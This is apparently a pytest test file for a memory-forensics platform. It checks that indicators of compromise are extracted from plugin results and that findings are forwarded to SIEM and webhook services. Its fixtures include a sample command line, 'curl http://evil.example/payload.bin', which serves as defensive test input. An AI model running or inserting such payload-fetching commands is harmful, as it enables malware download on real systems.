"""P1 phase 0 (IOCs extracted when a result finishes) and R4 (orochi.event/v1 events for SIEM and webhooks)."""

import json
from unittest import mock

import pytest
from guardian.shortcuts import assign_perm

from orochi.website.defaults import RESULT_STATUS_SUCCESS, SERVICE_SIEM, SERVICE_WEBHOOK
from orochi.website.detection.rules import DetectionResult
from orochi.website.events import EVENT_SCHEMA, build_event, service_accepts
from orochi.website.ioc import extract_result_iocs
from orochi.website.models import DumpIOC, Plugin, Result, Service, Value

pytestmark = pytest.mark.django_db


def _result(dump, plugin_name, rows):
    plugin = Plugin.objects.get_or_create(name=plugin_name, defaults={"operating_system": "Windows"})[0]
    result = Result.objects.create(dump=dump, plugin=plugin, result=RESULT_STATUS_SUCCESS)
    Value.objects.bulk_create([Value(result=result, value=r) for r in rows])
    return result


NETSCAN = [
    {"ForeignAddr": "185.220.101.47", "ForeignPort": 443, "PID": 1337, "Owner": "powershell.exe", "Proto": "TCPv4"},
    {"ForeignAddr": "185.220.101.47", "ForeignPort": 443, "PID": 1338, "Owner": "powershell.exe", "Proto": "TCPv4"},
    {"ForeignAddr": "10.0.0.5", "ForeignPort": 445, "PID": 4, "Owner": "System", "Proto": "TCPv4"},
]


def test_extract_result_iocs_only_reads_that_result(dump):
    result = _result(dump, "windows.netscan.NetScan", NETSCAN)
    _result(dump, "windows.cmdline.CmdLine", [{"PID": 1, "Args": "curl http://evil.example/payload.bin"}])
    saved = extract_result_iocs(result)
    assert [(i.ioc_type, i.value) for i in saved] == [("ip", "185.220.101.47")]  # private IPs skipped, deduped
    assert DumpIOC.objects.filter(dump=dump).count() == 1


def test_finished_result_extracts_iocs_before_workflows(dump):
    from orochi.website.tasks import on_result_finished_task

    result = _result(dump, "windows.cmdline.CmdLine", [{"PID": 9, "Args": "curl http://evil.example/payload.bin"}])
    seen = {}

    def fake_advance(res):
        seen["iocs"] = DumpIOC.objects.filter(dump=res.dump).count()
        return 0

    with mock.patch("orochi.website.workflows.advance_runs_for_result", side_effect=fake_advance):
        out = on_result_finished_task.func(result.pk)
    assert out["iocs"] >= 1 and seen["iocs"] == out["iocs"]
    assert DumpIOC.objects.filter(dump=dump, ioc_type="url", value="http://evil.example/payload.bin").exists()


def test_event_shape_and_filters(dump):
    event = build_event("triage.findings", title="<b>T</b>", message="a<br>b", severity="High", dump=dump, url="/x")
    assert event["schema"] == EVENT_SCHEMA and event["type"] == "triage.findings" and event["event"] == "finding"
    assert event["title"] == "T" and event["message"] == "a\nb" and event["dump"]["index"] == dump.index
    assert build_event("bogus", title="t")["type"] == "notification"
    svc = Service(name=SERVICE_SIEM, url="https://siem", key="", event_types=["triage.*", "hunt.finished"])
    assert service_accepts(svc, "triage.findings") and service_accepts(svc, "hunt.finished")
    assert not service_accepts(svc, "watchlist.hit")
    assert service_accepts(Service(name=SERVICE_SIEM, url="u", key=""), "anything")


def test_triage_findings_reach_the_siem_once(dump, admin, analyst_user, user, django_capture_on_commit_callbacks):
    from orochi.website.detection.engine import notify_new_serious_findings

    for u in (analyst_user, user):
        assign_perm("website.can_see", u, dump)
    Service.objects.create(name=SERVICE_SIEM, url="https://siem.example/services/collector", key="")
    det = DetectionResult("R1", "Injected code", "memory", "Critical", 45, "T1055", "d", "MZ", "pid 4", {"PID": 4})
    with (
        mock.patch("orochi.website.integrations.forward_to_siem", return_value={"success": True}) as fwd,
        mock.patch("orochi.website.signals.notify_external_safely") as personal,
        django_capture_on_commit_callbacks(execute=True),
    ):
        notify_new_serious_findings(dump, [det])
    assert fwd.call_count == 1  # once, although several users can see the dump
    assert personal.call_count == 1  # one call for every recipient
    assert len(personal.call_args.args[0]) >= 3
    assert personal.call_args.kwargs["event"]["type"] == "triage.findings"
    event = fwd.call_args.args[0]
    assert event["type"] == "triage.findings" and event["severity"] == "Critical"
    assert event["findings"][0]["rule_id"] == "R1" and len(event["findings"][0]["fingerprint"]) == 64
    assert event["url"].endswith(f"/dump/{dump.index}/triage")


def test_webhook_payload_is_the_event_with_legacy_keys(analyst_user, dump, django_capture_on_commit_callbacks):
    from orochi.website.notifications import send_external_notifications

    analyst_user.enable_notifications = True
    analyst_user.notify_via_webhook = True
    analyst_user.save()
    Service.objects.create(
        name=SERVICE_WEBHOOK, url="https://hooks.example/orochi", key="", event_types=["watchlist.*"]
    )
    event = build_event("watchlist.hit", title="Watchlist match", message="m", dump=dump)
    ok = mock.Mock(status_code=200)
    with mock.patch("orochi.website.notifications.requests.post", return_value=ok) as post:
        with django_capture_on_commit_callbacks(execute=True):
            send_external_notifications(analyst_user, "Watchlist match", "m", event_type="finding", event=event)
        payload = json.loads(post.call_args.kwargs["data"])
        assert payload["schema"] == EVENT_SCHEMA and payload["type"] == "watchlist.hit"
        assert payload["event"] == "finding" and payload["user"] == analyst_user.username
        assert payload["recipients"] == [analyst_user.username]
        assert post.call_args.kwargs["headers"]["X-Orochi-Event-Id"] == event["id"]
        other = build_event("hunt.finished", title="Hunt")
        post.reset_mock()
        with django_capture_on_commit_callbacks(execute=True):
            send_external_notifications(analyst_user, "Hunt", "m", event_type="task", event=other)
        assert post.call_count == 0  # filtered by the service's event_types


def test_legacy_notification_still_reaches_the_siem(analyst_user, django_capture_on_commit_callbacks):
    from orochi.website.notifications import send_external_notifications

    Service.objects.create(name=SERVICE_SIEM, url="https://siem.example", key="")
    with (
        mock.patch("orochi.website.integrations.forward_to_siem", return_value={"success": True}) as fwd,
        django_capture_on_commit_callbacks(execute=True),
    ):
        send_external_notifications(analyst_user, "Plugin Updated", "<b>pslist</b> done", event_type="dump")
    event = fwd.call_args.args[0]
    assert event["type"] == "dump.status" and event["event"] == "dump" and event["message"] == "pslist done"
    assert event["actor"] == analyst_user.username
